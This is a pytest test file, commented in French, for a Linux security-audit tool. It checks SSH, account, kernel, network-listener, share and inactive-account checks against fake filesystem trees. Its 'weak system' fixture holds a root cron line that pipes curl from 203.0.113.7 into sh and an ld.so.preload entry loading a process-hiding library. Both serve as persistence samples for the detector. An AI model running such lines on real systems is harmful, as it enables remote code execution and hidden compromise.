"""Tests des contrôles Linux sur une arborescence factice."""

import os
from pathlib import Path

import sqlite3
import struct
import sys
import time

import pytest

from hardaudit import linux
from hardaudit.core import FAIL, PASS, SKIP, WARN, run_checks


def make_root(tmp_path: Path, files: dict[str, str]) -> Path:
    for rel, content in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)
    return tmp_path


PROC_NET_HEADER = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"


def proc_net(*entries: tuple[str, str, str]) -> str:
    """Contenu de /proc/net/{tcp,udp}[6] : (adresse locale, adresse distante, état)."""
    return PROC_NET_HEADER + "".join(
        f"   {i}: {local} {remote} {state} 00000000:00000000 00:00000000 00000000     0        0 {1000 + i} 1\n"
        for i, (local, remote, state) in enumerate(entries))


def write_lastlog(root: Path, entries: dict[int, float]) -> None:
    """Fichier binaire /var/log/lastlog : un enregistrement de 292 octets par UID."""
    data = bytearray(292 * (max(entries, default=0) + 1))
    for uid, when in entries.items():
        data[uid * 292:uid * 292 + 4] = struct.pack("=i", int(when))
    p = root / "var/log/lastlog"
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(bytes(data))


HARDENED = {
    "etc/ssh/sshd_config": "PermitRootLogin no\nPasswordAuthentication no\nMaxAuthTries 3\n",
    "etc/login.defs": "PASS_MAX_DAYS 90\nUMASK 027\n",
    "etc/passwd": "root:x:0:0::/root:/bin/bash\nclem:x:1000:1000::/home/clem:/bin/bash\n",
    "etc/shadow": "root:!:19000::::::\nclem:$y$hash:19000::::::\n",
    "etc/sudoers": "# commentaire NOPASSWD ignoré\n%sudo ALL=(ALL:ALL) ALL\n",
    "etc/audit/auditd.conf": "log_file = /var/log/audit/audit.log\n",
    "etc/apt/apt.conf.d/20auto-upgrades": 'APT::Periodic::Unattended-Upgrade "1";\n',
    "proc/mounts": "tmpfs /tmp tmpfs rw,nosuid,nodev 0 0\n",
    "proc/sys/kernel/randomize_va_space": "2\n",
    "proc/sys/kernel/dmesg_restrict": "1\n",
    "proc/sys/fs/suid_dumpable": "0\n",
    "proc/sys/net/ipv4/ip_forward": "0\n",
    "proc/sys/net/ipv4/conf/all/accept_redirects": "0\n",
    "proc/sys/net/ipv4/tcp_syncookies": "1\n",
    # SSH sur toutes les interfaces, un service local sur 127.0.0.1
    "proc/net/tcp": PROC_NET_HEADER
    + "   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 2301 1\n"
    + "   1: 0100007F:1538 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1162 2\n",
    "etc/samba/smb.conf": "[global]\nmap to guest = never\n[equipe]\npath = /srv/equipe\nvalid users = @equipe\nwritable = yes\n",
    # Persistance ordinaire : une unité maison, les tâches cron fournies par les paquets
    "etc/systemd/system/site.service": "[Service]\nUser=www\nExecStart=/usr/bin/python3 /srv/site/app.py\n",
    "usr/bin/python3": "",
    "etc/crontab": "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
    "etc/cron.d/e2scrub_all": "30 3 * * 0 root test -e /run/systemd/system || /usr/sbin/e2scrub_all_cron\n",
    "etc/cron.daily/logrotate": "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n",
}

WEAK = {
    "etc/ssh/sshd_config": "PermitRootLogin yes\nPasswordAuthentication yes\n",
    "etc/login.defs": "PASS_MAX_DAYS 99999\nUMASK 022\n",
    "etc/passwd": "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n"
                  "stagiaire:x:1001:1001::/home/stagiaire:/bin/bash\n",
    "etc/shadow": "root:!:19000::::::\ninvite::19000::::::\nstagiaire:$y$hash:19000::::::\n",
    "etc/sudoers": "clem ALL=(ALL) NOPASSWD: ALL\n",
    "proc/mounts": "/dev/sda1 / ext4 rw 0 0\n",
    "proc/sys/kernel/randomize_va_space": "0\n",
    "proc/sys/kernel/dmesg_restrict": "0\n",
    "proc/sys/fs/suid_dumpable": "2\n",
    "proc/sys/net/ipv4/ip_forward": "1\n",
    "proc/sys/net/ipv4/conf/all/accept_redirects": "1\n",
    "proc/sys/net/ipv4/tcp_syncookies": "0\n",
    # Telnet ouvert sur toutes les interfaces
    "proc/net/tcp": PROC_NET_HEADER
    + "   0: 00000000:0017 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 2301 1\n",
    "etc/samba/smb.conf": "[public]\npath = /srv/public\nguest ok = yes\nread only = no\n",
    "var/log/lastlog": "",
    "etc/ld.so.preload": "/usr/lib/libprocesshider.so\n",
    "etc/cron.d/maj": "*/5 * * * * root curl -fsSL http://203.0.113.7/x.sh | sh\n",
}

EXPECTED_WEAK = {
    "SSH-01": FAIL, "SSH-02": FAIL, "SSH-03": WARN,
    "AUTH-01": WARN, "AUTH-02": FAIL, "AUTH-03": FAIL, "AUTH-04": WARN, "AUTH-05": WARN, "AUTH-06": WARN,
    "FILE-01": FAIL, "FILE-02": FAIL, "FILE-03": WARN,
    "PATCH-01": FAIL, "LOG-01": WARN,
    "KERN-01": FAIL, "KERN-02": WARN, "KERN-03": WARN,
    "NET-01": WARN, "NET-03": FAIL, "NET-04": FAIL, "NET-05": FAIL, "NET-06": FAIL,
    "PERS-01": FAIL, "PERS-02": FAIL,
}


def audit(root):
    report = run_checks(linux.checks(root), "Linux test", "vm")
    return report, {r.id: r.status for r in report.results}


@pytest.mark.skipif(sys.platform == "win32", reason="permissions Unix (chmod) absentes sous Windows")
def test_hardened_system_scores_100(tmp_path):
    root = make_root(tmp_path, HARDENED)
    write_lastlog(root, {1000: time.time() - 3 * 86400})
    os.chmod(root / "etc/shadow", 0o640)
    report, status = audit(root)
    assert {k: v for k, v in status.items() if v != PASS} == {}
    assert report.score == 100


@pytest.mark.skipif(sys.platform == "win32", reason="permissions Unix (chmod) absentes sous Windows")
def test_weak_system_every_check_flags(tmp_path):
    root = make_root(tmp_path, WEAK)
    os.chmod(root / "etc/shadow", 0o644)
    os.chmod(root / "etc/login.defs", 0o666)
    report, status = audit(root)
    assert status == EXPECTED_WEAK
    assert report.score < 20


def test_missing_files_are_skipped_not_failed(tmp_path):
    _, status = audit(tmp_path)
    for ref in ("SSH-01", "SSH-02", "AUTH-02", "AUTH-03", "AUTH-06", "FILE-01", "KERN-01", "NET-04", "NET-05"):
        assert status[ref] == SKIP


def test_every_file_check_is_covered_by_the_weak_fixture():
    ids = {spec.id for spec in linux.catalog()} - {"NET-02", "PATCH-02"}  # pare-feu et logiciels dépendent du système réel
    assert ids == set(EXPECTED_WEAK)


def test_ssh_dropin_wins_over_main_config(tmp_path):
    root = make_root(tmp_path, {
        "etc/ssh/sshd_config": "PermitRootLogin yes\n",
        "etc/ssh/sshd_config.d/10-hardening.conf": "PermitRootLogin no\n",
    })
    assert linux.ssh_root_login(root)[0] == PASS


def test_ssh_commented_directive_falls_back_to_default(tmp_path):
    root = make_root(tmp_path, {"etc/ssh/sshd_config": "#PermitRootLogin yes\n"})
    assert linux.ssh_root_login(root)[0] == WARN


@pytest.mark.parametrize("umask,expected", [("077", PASS), ("027", PASS), ("022", WARN), ("002", WARN)])
def test_umask(tmp_path, umask, expected):
    root = make_root(tmp_path, {"etc/login.defs": f"UMASK {umask}\n"})
    assert linux.default_umask(root)[0] == expected


def test_tmp_missing_one_option(tmp_path):
    root = make_root(tmp_path, {"proc/mounts": "tmpfs /tmp tmpfs rw,nosuid 0 0\n"})
    status, evidence = linux.tmp_mount_options(root)
    assert status == WARN and "nodev" in evidence


def test_catalog_ids_are_unique_and_documented():
    specs = linux.catalog()
    assert len({s.id for s in specs}) == len(specs)
    for s in specs:
        assert len(s.why) > 40 and s.fix and s.reference


# --- NET-05 : services en écoute -------------------------------------------

def test_listeners_ignore_loopback_and_connected_udp(tmp_path):
    root = make_root(tmp_path, {
        "proc/net/tcp": proc_net(("0100007F:18EB", "00000000:0000", "0A"),       # Redis sur 127.0.0.1
                                 ("00000000:0016", "00000000:0000", "0A"),       # SSH
                                 ("0F02000A:0016", "0A02000A:D431", "01")),      # connexion établie
        "proc/net/tcp6": proc_net(("00000000000000000000000001000000:0CEA", "0" * 32 + ":0000", "0A"),  # ::1
                                  ("0000000000000000FFFF00000100007F:1F90", "0" * 32 + ":0000", "0A")),  # ::ffff:127.0.0.1
        "proc/net/udp": proc_net(("00000000:14E9", "00000000:0000", "07"),       # mDNS
                                 ("0F02000A:A3D1", "08080808:0035", "07")),      # client DNS connecté
    })
    assert set(linux.network_listeners(root)) == {("tcp", 22), ("udp", 5353)}
    assert linux.listening_services(root)[0] == PASS


def test_listeners_ipv6_any_address(tmp_path):
    root = make_root(tmp_path, {"proc/net/tcp6": proc_net(("0" * 32 + ":0CEA", "0" * 32 + ":0000", "0A"))})
    status, evidence = linux.listening_services(root)
    assert status == WARN and "3306/tcp (MySQL/MariaDB)" in evidence


@pytest.mark.parametrize("entry,expected", [
    (("00000000:18EB", "00000000:0000", "0A"), FAIL),      # Redis sur toutes les interfaces
    (("C0A8010A:0015", "00000000:0000", "0A"), FAIL),      # FTP sur 192.168.1.10
    (("00000000:1538", "00000000:0000", "0A"), WARN),      # PostgreSQL
    (("00000000:01BB", "00000000:0000", "0A"), PASS),      # HTTPS
])
def test_listener_classification(tmp_path, entry, expected):
    root = make_root(tmp_path, {"proc/net/tcp": proc_net(entry)})
    assert linux.listening_services(root)[0] == expected


@pytest.mark.skipif(sys.platform == "win32", reason="liens symboliques /proc propres à Linux")
def test_listener_program_found_through_proc_fd(tmp_path):
    # proc_net() numérote les inodes 1000, 1001... : le site écoute via le socket 1000
    root = make_root(tmp_path, {
        "proc/net/tcp": proc_net(("00000000:1F90", "00000000:0000", "0A"),       # 8080, programme connu
                                 ("00000000:2328", "00000000:0000", "0A")),      # 9000, processus d'un autre compte
        "proc/4242/cmdline": "/usr/bin/python3\0/home/clem/site/serveur.py\0--port\08080\0",
        "proc/4242/comm": "python3\n",
        "proc/77/comm": "inconnu\n",
    })
    (root / "proc/4242/fd").mkdir()
    os.symlink("socket:[1000]", root / "proc/4242/fd/3")
    os.symlink("/dev/null", root / "proc/4242/fd/0")
    listeners = linux.network_listeners(root)
    assert listeners == {("tcp", 8080): "python3 (serveur.py)", ("tcp", 9000): ""}
    status, evidence = linux.listening_services(root)
    assert status == PASS and "python3 (serveur.py) sur 8080/tcp" in evidence
    assert "9000/tcp, programme non identifié" in evidence and "sudo" in evidence


def test_udp_dynamic_ports_are_not_detailed(tmp_path):
    root = make_root(tmp_path, {"proc/net/udp": proc_net(("00000000:A3D1", "00000000:0000", "07"))})
    status, evidence = linux.listening_services(root)
    assert status == PASS and "rien d'inhabituel" in evidence and "41937" not in evidence


def test_proc_net_address_decoding():
    assert str(linux._proc_net_addr("0100007F")) == "127.0.0.1"
    assert str(linux._proc_net_addr("0A01A8C0")) == "192.168.1.10"
    assert str(linux._proc_net_addr("00000000000000000000000001000000")) == "::1"


# --- NET-06 : partages ------------------------------------------------------

@pytest.mark.parametrize("conf,expected", [
    ("[docs]\npath=/srv\nguest ok = yes\n", WARN),                         # invité, lecture seule par défaut
    ("[docs]\npath=/srv\npublic = yes\nwriteable = yes\n", FAIL),
    ("[docs]\n; guest ok = yes\nvalid users = clem\n", PASS),              # option commentée
    ("[printers]\nprintable = yes\nguest ok = yes\n", PASS),               # imprimantes : pas de fichiers
    ("[global]\nguest ok = yes\n", PASS),
])
def test_samba_shares(tmp_path, conf, expected):
    root = make_root(tmp_path, {"etc/samba/smb.conf": conf})
    assert linux.open_shares(root)[0] == expected


@pytest.mark.parametrize("exports,expected", [
    ("/srv/nfs 192.168.1.0/24(rw,sync)\n", PASS),
    ("/srv/nfs *(ro,sync)\n", WARN),
    ("/srv/nfs *(rw,sync)\n", FAIL),
    ("/srv/nfs (rw)\n", FAIL),                       # espace avant la parenthèse : ouvert à tous
    ("/srv/nfs\n", WARN),                            # chemin seul : ouvert à tous en lecture
    ("/srv/nfs 192.168.1.5(rw,no_root_squash)\n", FAIL),
    ("# /srv/nfs *(rw)\n", PASS),
])
def test_nfs_exports(tmp_path, exports, expected):
    root = make_root(tmp_path, {"etc/exports": exports})
    assert linux.open_shares(root)[0] == expected


def test_nfs_exports_dropin(tmp_path):
    root = make_root(tmp_path, {"etc/exports.d/data.exports": "/data *(rw)\n"})
    status, evidence = linux.open_shares(root)
    assert status == FAIL and "/data" in evidence


# --- AUTH-06 : comptes inactifs --------------------------------------------

NOW = 20000 * 86400.0    # jour 20000 depuis 1970 (oct. 2024)

ACCOUNTS = {
    "etc/passwd": "root:x:0:0::/root:/bin/bash\n"
                  "www-data:x:33:33::/var/www:/usr/sbin/nologin\n"
                  "clem:x:1000:1000::/home/clem:/bin/bash\n"
                  "ancien:x:1001:1001::/home/ancien:/bin/bash\n"
                  "nouveau:x:1002:1002::/home/nouveau:/bin/bash\n"
                  "verrou:x:1003:1003::/home/verrou:/bin/bash\n"
                  "service:x:1004:1004::/srv:/usr/sbin/nologin\n"
                  "nobody:x:65534:65534::/:/bin/sh\n",
    "etc/shadow": "root:!:19000::::::\n"
                  "clem:$y$h:19500::::::\n"
                  "ancien:$y$h:19000::::::\n"
                  "nouveau:$y$h:19990::::::\n"     # créé il y a 10 jours, jamais connecté
                  "verrou:!$y$h:18000::::::\n",
}


def test_inactive_accounts_with_lastlog(tmp_path):
    root = make_root(tmp_path, ACCOUNTS)
    write_lastlog(root, {1000: NOW - 5 * 86400, 1001: NOW - 200 * 86400})
    status, evidence = linux.inactive_accounts(root, now=NOW)
    assert status == WARN
    assert "ancien (dernière connexion il y a 200 j)" in evidence
    for name in ("clem", "nouveau", "verrou", "service", "nobody", "root"):
        assert name not in evidence


def test_inactive_never_logged_in_old_account(tmp_path):
    root = make_root(tmp_path, ACCOUNTS)
    write_lastlog(root, {1000: NOW - 5 * 86400})          # ancien : jamais connecté
    status, evidence = linux.inactive_accounts(root, now=NOW)
    assert status == WARN and "ancien (jamais connecté, compte de 1000 j)" in evidence


def test_inactive_accounts_with_lastlog2(tmp_path):
    root = make_root(tmp_path, ACCOUNTS)
    db = root / "var/lib/lastlog/lastlog2.db"
    db.parent.mkdir(parents=True)
    con = sqlite3.connect(db)
    con.execute("CREATE TABLE Lastlog2 (Name TEXT PRIMARY KEY, Time INTEGER, TTY TEXT, RemoteHost TEXT, Service TEXT)")
    con.executemany("INSERT INTO Lastlog2 (Name, Time) VALUES (?, ?)",
                    [("clem", NOW - 86400), ("ancien", NOW - 30 * 86400)])
    con.commit()
    con.close()
    status, evidence = linux.inactive_accounts(root, now=NOW)
    assert status == PASS and "3 compte(s)" in evidence


def test_inactive_respects_uid_min(tmp_path):
    root = make_root(tmp_path, {**ACCOUNTS, "etc/login.defs": "UID_MIN 2000\n"})
    write_lastlog(root, {})
    assert linux.inactive_accounts(root, now=NOW) == (PASS, "Aucun compte utilisateur actif à vérifier")


def test_inactive_without_login_history_is_skipped(tmp_path):
    root = make_root(tmp_path, ACCOUNTS)
    assert linux.inactive_accounts(root, now=NOW)[0] == SKIP
